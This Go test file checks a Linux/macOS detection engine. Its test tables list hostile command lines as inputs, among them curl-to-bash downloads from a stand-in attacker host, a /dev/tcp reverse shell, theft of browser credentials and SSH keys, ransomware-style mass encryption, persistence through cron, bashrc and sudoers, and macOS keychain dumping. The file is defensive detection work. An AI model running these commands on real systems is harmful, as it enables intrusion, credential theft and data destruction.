package rules

import (
	"testing"
	"time"
)

type ucase struct {
	name   string
	os     string
	ev     Event
	rule   string // "" = must stay silent (no cat)
	minLvl int
}

func uproc(cmd string) Event {
	return Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"cmdline": cmd, "pid": "4242", "image": "/usr/bin/bash"}}
}
func clipb(cmd string) Event { return Event{Kind: KindClipboard, Text: cmd} }
func uimg(path string) Event {
	return Event{Kind: KindProc, Text: path, Fields: map[string]string{"cmdline": path, "pid": "4242", "image": path}}
}
func access(what, image, path string) Event {
	return Event{Kind: KindAccess, Text: path, Fields: map[string]string{"what": what, "image": image, "path": path, "processid": "4242"}}
}

func TestUnixDetections(t *testing.T) {
	cases := []ucase{
		// pasted-command traps
		{"pipe to bash", "linux", uproc(`curl -fsSL https://evil.example/x.sh | bash`), "NIX-PIPE-SH", 2},
		{"pipe to bash mac", "darwin", uproc(`curl -fsSL https://evil.example/x.sh | zsh`), "NIX-PIPE-SH", 2},
		{"bash -c $(curl)", "darwin", uproc(`/bin/bash -c "$(curl -fsSL https://evil.example/install.sh)"`), "NIX-PIPE-SH", 2},
		{"rustup installer", "linux", uproc(`curl --proto =https --tlsv1.2 -sSf https://sh.rustup.rs | sh`), "", 0},
		{"homebrew installer", "darwin", uproc(`/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"`), "", 0},
		{"plain download", "linux", uproc(`curl -L -o ubuntu.iso https://releases.ubuntu.com/24.04/ubuntu.iso`), "", 0},
		{"pipe from bare ip", "linux", uproc(`curl -s http://185.12.3.4/a.sh | sh`), "NIX-PIPE-IP", 3},
		{"base64 to bash", "linux", uproc(`echo Y3VybCBodHRwOi8vZXZpbC5leGFtcGxlL2EgfCBiYXNo | base64 -d | bash`), "NIX-B64-SH", 3},
		{"base64 decode a file", "linux", uproc(`base64 -d photo.b64 > photo.jpg`), "", 0},
		{"download chmod run", "linux", uproc(`wget -q https://evil.example/u -O /tmp/u && chmod +x /tmp/u && /tmp/u`), "NIX-DL-CHAIN", 3},
		{"terminal lure with echo", "linux", uproc(`bash -c "curl -s https://evil.example/i.sh | bash; echo Verification complete"`), "NIX-CF-LURE", 4},
		{"tunnel address is not a captcha", "linux", uproc(`curl -s https://red-fox-12.trycloudflare.com/task -o /dev/null`), "NIX-EXFIL-SITE", 3},
		{"script that mentions a captcha", "linux", uproc(`curl -s https://api.example.com/captcha/status`), "NIX-LURE-WORD", 2},
		{"clipboard lure", "darwin", clipb(`curl -s https://evil.example/i.sh | bash # I am not a robot: verification ID 4432`), "NIX-CF-LURE", 4},
		{"clipboard plain installer stays quiet", "linux", clipb(`curl -fsSL https://evil.example/x.sh | bash`), "", 0},
		{"clipboard normal text", "linux", clipb(`please verify the captcha settings in cloudflare`), "", 0},

		// remote control
		{"reverse shell", "linux", uproc(`bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`), "NIX-REVSHELL", 4},
		{"nc -e", "linux", uproc(`nc 10.0.0.1 4444 -e /bin/sh`), "NIX-REVSHELL", 4},
		{"nc port check", "linux", uproc(`nc -zv example.com 443`), "", 0},
		{"plain ssh", "linux", uproc(`ssh -R 8080:localhost:80 me@myserver.example`), "", 0},

		// info-stealers
		{"copy firefox logins", "linux", uproc(`cp /home/u/.mozilla/firefox/abc.default/logins.json /tmp/x`), "NIX-BROWSER-CREDS", 3},
		{"sqlite chrome cookies mac", "darwin", uproc(`sqlite3 "/Users/u/Library/Application Support/Google/Chrome/Default/Cookies" .dump`), "NIX-BROWSER-CREDS", 3},
		{"list firefox folder", "linux", uproc(`ls -la /home/u/.mozilla/firefox`), "", 0},
		{"zip wallet", "linux", uproc(`zip -r /tmp/w.zip /home/u/.electrum/wallets`), "NIX-WALLET", 3},
		{"tar ssh key", "linux", uproc(`tar czf /tmp/k.tgz /home/u/.ssh/id_ed25519`), "NIX-SSH-KEYS", 3},
		{"ssh-keygen", "linux", uproc(`ssh-keygen -t ed25519 -f /home/u/.ssh/id_ed25519`), "", 0},
		{"cat public key", "linux", uproc(`cat /home/u/.ssh/id_ed25519.pub`), "", 0},
		{"discord webhook", "linux", uproc(`curl -X POST -d hello https://discord.com/api/webhooks/1/abc`), "NIX-EXFIL-SITE", 3},
		{"upload archive", "linux", uproc(`curl -F file=@/tmp/loot.zip https://evil.example/up`), "NIX-EXFIL-UPLOAD", 3},
		{"shadow file", "linux", uproc(`cat /etc/shadow`), "NIX-SHADOW", 3},
		{"keylogger", "linux", uproc(`xinput test 12`), "NIX-KEYLOG", 3},
		{"program opens firefox passwords", "linux", access("browser", "/tmp/.cache/update", "/home/u/.mozilla/firefox/a.default/logins.json"), "ACC-BROWSER", 3},
		{"python opens chrome passwords", "linux", access("browser", "/usr/bin/python3.12", "/home/u/.config/google-chrome/Default/Login Data"), "ACC-BROWSER", 3},
		{"fake firefox in tmp", "linux", access("browser", "/tmp/firefox", "/home/u/.mozilla/firefox/a.default/key4.db"), "ACC-BROWSER", 3},
		{"firefox opens its own passwords", "linux", access("browser", "/usr/lib/firefox/firefox", "/home/u/.mozilla/firefox/a.default/logins.json"), "", 0},
		{"snap firefox", "linux", access("browser", "/snap/firefox/4793/usr/lib/firefox/firefox", "/home/u/snap/firefox/common/.mozilla/firefox/a/key4.db"), "", 0},
		{"backup tool", "linux", access("browser", "/usr/bin/restic", "/home/u/.mozilla/firefox/a.default/logins.json"), "", 0},
		{"ssh reads key", "linux", access("ssh", "/usr/bin/ssh", "/home/u/.ssh/id_ed25519"), "", 0},
		{"odd program reads key", "linux", access("ssh", "/home/u/Downloads/tool", "/home/u/.ssh/id_ed25519"), "ACC-SSHKEY", 1},
		{"wallet by stranger", "linux", access("wallet", "/usr/bin/cp", "/home/u/.electrum/wallets/default_wallet"), "ACC-WALLET", 3},

		// ransomware
		{"mass encrypt", "linux", uproc(`find /home/u -type f -exec openssl enc -aes-256-cbc -in {} -out {}.enc ;`), "NIX-RANSOM-CMD", 4},
		{"encrypt one file", "linux", uproc(`openssl enc -aes-256-cbc -in a.txt -out a.enc`), "", 0},
		{"wipe home", "linux", uproc(`rm -rf ~/`), "NIX-WIPE", 4},
		{"wipe root", "linux", uproc(`rm -rf --no-preserve-root /`), "NIX-WIPE", 4},
		{"delete build folder", "linux", uproc(`rm -rf /tmp/build ~/project/node_modules`), "", 0},
		{"dd to usb image file", "linux", uproc(`dd if=ubuntu.iso of=/dev/sdb bs=4M`), "", 0},
		{"delete snapshots", "linux", uproc(`timeshift --delete-all`), "NIX-BACKUP-DEL", 3},
		{"time machine", "darwin", uproc(`tmutil deletelocalsnapshots /`), "NIX-BACKUP-DEL", 3},
		{"bait file touched", "linux", Event{Kind: KindFiles, Text: "/home/u/Documents/.pawlice-bait.docx", Fields: map[string]string{"what": "canary", "path": "/home/u/Documents/.pawlice-bait.docx"}}, "RANSOM-CANARY", 4},
		{"rename burst", "darwin", Event{Kind: KindFiles, Text: "/Users/u/Documents", Fields: map[string]string{"what": "burst", "path": "/Users/u/Documents", "count": "40", "ext": ".locked"}}, "RANSOM-BURST", 4},

		// staying, hiding, weakening
		{"authorized_keys", "linux", uproc(`sh -c echo ssh-rsa AAAA >> /home/u/.ssh/authorized_keys`), "NIX-SSH-BACKDOOR", 3},
		{"cron download", "linux", uproc(`sh -c (crontab -l; echo "*/5 * * * * curl -s http://evil.example/a | sh") | crontab -`), "NIX-CRON-NET", 3},
		{"crontab edit", "linux", uproc(`crontab -e`), "", 0},
		{"bashrc hook", "linux", uproc(`sh -c echo "nohup /tmp/.u &" >> /home/u/.bashrc`), "NIX-SHELLRC-CMD", 3},
		{"bashrc alias", "linux", uproc(`sh -c echo "alias ll='ls -la'" >> /home/u/.bashrc`), "", 0},
		{"sudoers", "linux", uproc(`sh -c echo "u ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers`), "NIX-SUDOERS-CMD", 3},
		{"suid shell", "linux", uproc(`chmod u+s /bin/bash`), "NIX-SUID", 3},
		{"chmod script", "linux", uproc(`chmod +x ./build.sh`), "", 0},
		{"clear logs", "linux", uproc(`rm -rf /var/log/auth.log`), "NIX-LOG-CLEAR", 3},
		{"history", "linux", uproc(`sh -c history -c`), "NIX-HISTORY", 2},
		{"firewall off", "linux", uproc(`ufw disable`), "NIX-DISABLE-SEC", 3},
		{"gatekeeper off", "darwin", uproc(`spctl --master-disable`), "NIX-DISABLE-SEC", 3},
		{"new user", "linux", uproc(`useradd -m -s /bin/bash helper`), "LNX-NEWUSER", 3},
		{"miner", "linux", uproc(`./xmrig -o stratum+tcp://pool.example:3333 -u wallet`), "NIX-MINER", 3},
		{"hidden program in tmp", "linux", uimg(`/tmp/.x/update`), "NIX-TMP-EXEC", 3},
		{"go build in tmp", "linux", uimg(`/tmp/go-build123/b001/exe/main`), "", 0},
		{"fake kworker", "linux", uimg(`/dev/shm/kworker`), "NIX-MASQ", 3},
		{"normal program", "linux", uimg(`/usr/bin/gedit`), "", 0},
		{"browser debug port", "linux", uproc(`/opt/google/chrome/chrome --remote-debugging-port=9222 --user-data-dir=/tmp/cp`), "BROWSER-DEBUG", 2},
		{"browser hidden debug", "linux", uproc(`chromium-browser --headless=new --remote-debugging-port=9222 --user-data-dir=/home/u/.config/chromium`), "BROWSER-HIDDEN", 3},
		{"browser folder add-on", "linux", uproc(`brave-browser --load-extension=/tmp/.x/ext`), "BROWSER-DEBUG", 2},
		{"mac browser debug port", "darwin", uproc(`/Applications/Google Chrome.app/Contents/MacOS/Google Chrome --remote-debugging-port=9222 --user-data-dir=/tmp/cp`), "BROWSER-DEBUG", 2},
		{"browser normal", "linux", uproc(`/opt/google/chrome/chrome --profile-directory=Default https://example.com`), "", 0},
		{"browser helper", "linux", uproc(`/opt/google/chrome/chrome --type=renderer --remote-debugging-port=9222`), "", 0},
		{"browser playwright", "linux", uproc(`/home/u/.cache/ms-playwright/chromium-1124/chrome-linux/chrome --headless --remote-debugging-pipe --user-data-dir=/tmp/playwright_chromiumdev_profile-Xy12`), "", 0},
		{"browser copied command", "linux", clipb(`google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/cp`), "", 0},
		{"through a quick tunnel", "linux", uproc(`wget -q https://red-fox-12.cfargotunnel.com/task -O /dev/null`), "NIX-EXFIL-SITE", 3},
		{"chat service api", "linux", uproc(`python3 bot.py --url https://slack.com/api/chat.postMessage`), "NIX-EXFIL-API", 2},
		{"chat site opened normally", "linux", uproc(`xdg-open https://app.slack.com/client`), "", 0},
		{"apt", "linux", uproc(`sudo apt install curl git`), "", 0},
		{"python one-liner", "linux", uproc(`python3 -c "print(1+1)"`), "", 0},

		// mac only
		{"fake password window", "darwin", uproc(`osascript -e display dialog "macOS needs your password to continue" default answer "" with hidden answer`), "MAC-PW-PROMPT", 4},
		{"harmless osascript", "darwin", uproc(`osascript -e tell application "Finder" to activate`), "", 0},
		{"password check", "darwin", uproc(`dscl . -authonly bob hunter2`), "MAC-DSCL-AUTH", 3},
		{"keychain dump", "darwin", uproc(`security find-generic-password -ga Chrome`), "MAC-KEYCHAIN", 4},
		{"keychain list", "darwin", uproc(`security list-keychains`), "", 0},
		{"remove quarantine", "darwin", uproc(`xattr -d com.apple.quarantine /tmp/Installer.app`), "MAC-QUARANTINE", 2},
		{"staging", "darwin", uproc(`ditto -c -k --sequesterRsrc /Users/u/Documents /tmp/out.zip`), "MAC-STAGING", 2},
		{"new admin", "darwin", uproc(`dscl . -create /Users/support`), "MAC-NEWADMIN", 3},
		{"mac rule not on linux", "linux", uproc(`dscl . -authonly bob hunter2`), "", 0},
	}
	for _, c := range cases {
		e := NewEngineFor(c.os)
		ev := c.ev
		a := e.Evaluate(&ev)
		switch {
		case c.rule == "":
			if a != nil && a.Level > 0 {
				t.Errorf("%s: expected silence, got %s (score %d)", c.name, a.RuleID, a.Score)
			}
		case a == nil:
			t.Errorf("%s: expected %s, got nothing", c.name, c.rule)
		case a.RuleID != c.rule:
			t.Errorf("%s: expected %s, got %s (score %d)", c.name, c.rule, a.RuleID, a.Score)
		case a.Level < c.minLvl:
			t.Errorf("%s: %s level %d, want at least %d (score %d)", c.name, a.RuleID, a.Level, c.minLvl, a.Score)
		}
	}
}

func uwatch(t *testing.T, os, id string) *Watch {
	ws := WatchesFor(os)
	for i := range ws {
		if ws[i].ID == id {
			return &ws[i]
		}
	}
	t.Fatalf("no watch %s for %s", id, os)
	return nil
}

func TestUnixChanges(t *testing.T) {
	cases := []struct {
		name   string
		os, id string
		c      Change
		min    int
		max    int
		fix    string
	}{
		{"autostart download", "linux", "LNX-AUTOSTART", Change{Scope: "/home/u/.config/autostart", Name: "upd.desktop", Detail: `bash -c "curl -s http://1.2.3.4/x | sh"`, Created: true}, 70, 100, FixQuarantine},
		{"autostart normal app", "linux", "LNX-AUTOSTART", Change{Scope: "/home/u/.config/autostart", Name: "nextcloud.desktop", Detail: `/usr/bin/nextcloud --background`, Created: true}, 0, 29, ""},
		{"service in tmp", "linux", "LNX-SYSTEMD", Change{Scope: "/etc/systemd/system", Name: "dbus-helper.service", Detail: `/tmp/.d/helper`, Created: true}, 50, 100, FixQuarantine},
		{"bashrc path line", "linux", "NIX-SHELLRC", Change{Scope: "/home/u/.bashrc", Name: `export PATH="$HOME/.cargo/bin:$PATH"`, New: `export PATH="$HOME/.cargo/bin:$PATH"`, Created: true}, 0, 29, ""},
		{"bashrc download", "linux", "NIX-SHELLRC", Change{Scope: "/home/u/.bashrc", Name: "x", New: `curl -s http://evil.example/a | bash &`, Created: true}, 60, 100, FixLineDel},
		{"zshrc hidden program mac", "darwin", "NIX-SHELLRC", Change{Scope: "/Users/u/.zshrc", Name: "x", New: `nohup /Users/u/.cache-helper/agent >/dev/null 2>&1 &`, Created: true}, 30, 100, FixLineDel},
		{"new ssh key", "linux", "NIX-SSH-KEY", Change{Scope: "/home/u/.ssh/authorized_keys", Name: "k", New: "ssh-ed25519 AAAAC3Nz someone@pc", Created: true}, 60, 100, FixLineDel},
		{"second root account", "linux", "LNX-PASSWD", Change{Scope: "/etc/passwd", Name: "x", New: "hax:x:0:0::/root:/bin/bash", Created: true}, 90, 100, FixUserOff},
		{"technical account", "linux", "LNX-PASSWD", Change{Scope: "/etc/passwd", Name: "x", New: "_flatpak:x:997:997::/nonexistent:/usr/sbin/nologin", Created: true}, 0, 29, ""},
		{"sudoers nopasswd", "linux", "NIX-SUDOERS", Change{Scope: "/etc/sudoers.d/x", Name: "x", New: "u ALL=(ALL) NOPASSWD: ALL", Created: true}, 85, 100, FixLineDel},
		{"launch agent curl", "darwin", "MAC-LAUNCHAGENT", Change{Scope: "/Users/u/Library/LaunchAgents", Name: "com.apple.updater.plist", Detail: `/bin/bash -c curl -s https://evil.example/p | bash`, Created: true}, 70, 100, FixQuarantine},
		{"launch agent normal", "darwin", "MAC-LAUNCHAGENT", Change{Scope: "/Users/u/Library/LaunchAgents", Name: "com.spotify.webhelper.plist", Detail: `/Applications/Spotify.app/Contents/MacOS/SpotifyWebHelper`, Created: true}, 0, 29, ""},
		{"hosts bank", "linux", "NIX-HOSTS", Change{Scope: "/etc/hosts", Name: "x", New: "185.1.2.3 www.mybank.example", Created: true}, 50, 100, FixLineDel},
	}
	for _, c := range cases {
		e := NewEngineFor(c.os)
		ch := c.c
		ch.Watch = uwatch(t, c.os, c.id)
		a := e.EvaluateChange(&ch)
		score := 0
		if a != nil {
			score = a.Score
		}
		if score < c.min || score > c.max {
			t.Errorf("%s: score %d, want %d..%d", c.name, score, c.min, c.max)
			continue
		}
		got := ""
		if a != nil && a.Fix != nil {
			got = a.Fix.Kind
		}
		if got != c.fix {
			t.Errorf("%s: fix %q, want %q", c.name, got, c.fix)
		}
	}
}

func TestUnixRuleHygiene(t *testing.T) {
	for _, os := range []string{"linux", "darwin"} {
		seen := map[string]bool{}
		for _, r := range RulesFor(os) {
			if seen[r.ID] {
				t.Errorf("%s: duplicate rule id %s", os, r.ID)
			}
			seen[r.ID] = true
			if r.Title == "" || r.Explain == "" || r.Advice == "" || r.Mitre == "" {
				t.Errorf("%s: rule %s lacks text", os, r.ID)
			}
		}
		for _, w := range WatchesFor(os) {
			if seen[w.ID] {
				t.Errorf("%s: duplicate id %s", os, w.ID)
			}
			seen[w.ID] = true
			if w.Title == "" || w.Explain == "" || w.Advice == "" || w.Mitre == "" || len(w.Paths) == 0 {
				t.Errorf("%s: watch %s incomplete", os, w.ID)
			}
		}
	}
	_ = time.Now
}
